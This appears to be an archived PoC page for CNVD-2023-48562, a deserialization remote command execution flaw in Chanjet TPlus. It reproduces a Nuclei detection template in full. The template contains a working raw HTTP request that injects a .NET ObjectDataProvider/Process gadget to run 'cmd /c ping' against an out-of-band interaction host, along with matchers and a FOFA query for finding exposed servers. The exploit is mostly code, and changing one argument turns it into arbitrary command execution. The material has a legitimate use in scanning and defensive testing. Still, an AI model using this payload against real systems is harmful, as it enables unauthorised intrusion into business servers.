---
title: 'CNVD-2023-48562: Chanjet TPlus GetStoreWarehouseByStore - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Chanjet TPlus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-48562.yaml
biupoc_url: https://poc.biu.life/ti/aFCHQFZXz5AYSeZtYqINRgRmxI0pcSd153pWxK5hXB1_rxW7OTTCtsN6fKt1AUtrJzcQrejdWhIlFXmoPtyueMU_roB_GStwC-7eUMtvRVOukBISALqiB-OH8cd9fjHL3aLS-Pry
references:
- https://s4e.io/tools/chanjet-tplus-getstorewarehousebystore-rce-CNVD-2023-48562
- https://www.vulncheck.com/advisories/changjetong-tplus-getstorewarehousebystore-deserialization-rce
- https://github.com/advisories/GHSA-rx3f-2v3q-q7mq
- https://pentest-tools.com/vulnerabilities-exploits/chanjet-tplus-getstorewarehousebystore-remote-command-execution-cnvd-2023-48562_28569
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/projectdiscovery/nuclei-templates/issues/13550
- https://www.ddpoc.com/poc/DVB-2023-4566.html
---

# CNVD-2023-48562: Chanjet TPlus GetStoreWarehouseByStore - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aFCHQFZXz5AYSeZtYqINRgRmxI0pcSd153pWxK5hXB1_rxW7OTTCtsN6fKt1AUtrJzcQrejdWhIlFXmoPtyueMU_roB_GStwC-7eUMtvRVOukBISALqiB-OH8cd9fjHL3aLS-Pry) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chanjet TPlus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Changjet Tplus has a front-end remote code execution vulnerability. An attacker can use the GetStoreWarehouseByStore method to inject a serialized payload and execute arbitrary commands. This ultimately results in leakage of sensitive server information or code execution.

## PoC

```yaml
id: CNVD-2023-48562

info:
  name: Chanjet TPlus GetStoreWarehouseByStore - Remote Command Execution
  author: SleepingBag945
  severity: critical
  description: |
    Changjet Tplus has a front-end remote code execution vulnerability. An attacker can use the GetStoreWarehouseByStore method to inject a serialized payload and execute arbitrary commands. This ultimately results in leakage of sensitive server information or code execution.
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20GetStoreWarehouseByStore%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
    - https://github.com/MrWQ/vulnerability-paper/blob/7551f7584bd35039028b1d9473a00201ed18e6b2/bugs/%E7%95%85%E6%8D%B7%E9%80%9A%20T%2B%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  classification:
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="畅捷通-TPlus"
  tags: cnvd,cnvd2023,chanjettplus,rce,oast,vuln

http:
  - raw:
      - |
        POST /tplus/ajaxpro/Ufida.T.CodeBehind._PriorityLevel,App_Code.ashx?method=GetStoreWarehouseByStore HTTP/1.1
        Host: {{Hostname}}
        X-Ajaxpro-Method: GetStoreWarehouseByStore

        {
          "storeID":{
            "__type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
            "MethodName":"Start",
            "ObjectInstance":{
            "__type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
            "StartInfo":{
              "__type":"System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
              "FileName":"cmd",
              "Arguments":"/c ping {{interactsh-url}}"
            }
            }
          }
        }

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "actorId或archivesId不能为空"
          - "\"Type\":\"System.ArgumentException\""
          - "Object reference not set to an instance of an object"
          - "System.NullReferenceException"
        condition: or

      - type: word
        part: interactsh_protocol
        words:
          - "dns"
# digest: 490a004630440220772d1d2d6cb329d5d59e3963a7061111663d96b3f997c677723414e1df461ad6022011fd359134e0b30d65982f710f1f0471e266b0c64ef1f8ed424bad42c50f2d05:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2023-48562-chanjet-tplus-getstorewarehousebystore-remote-command-execution.yaml`](../../pocs/2025/2025_cnvd-2023-48562-chanjet-tplus-getstorewarehousebystore-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-48562.yaml
- https://s4e.io/tools/chanjet-tplus-getstorewarehousebystore-rce-CNVD-2023-48562
- https://www.vulncheck.com/advisories/changjetong-tplus-getstorewarehousebystore-deserialization-rce
- https://github.com/advisories/GHSA-rx3f-2v3q-q7mq
- https://pentest-tools.com/vulnerabilities-exploits/chanjet-tplus-getstorewarehousebystore-remote-command-execution-cnvd-2023-48562_28569
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/projectdiscovery/nuclei-templates/issues/13550
- https://www.ddpoc.com/poc/DVB-2023-4566.html
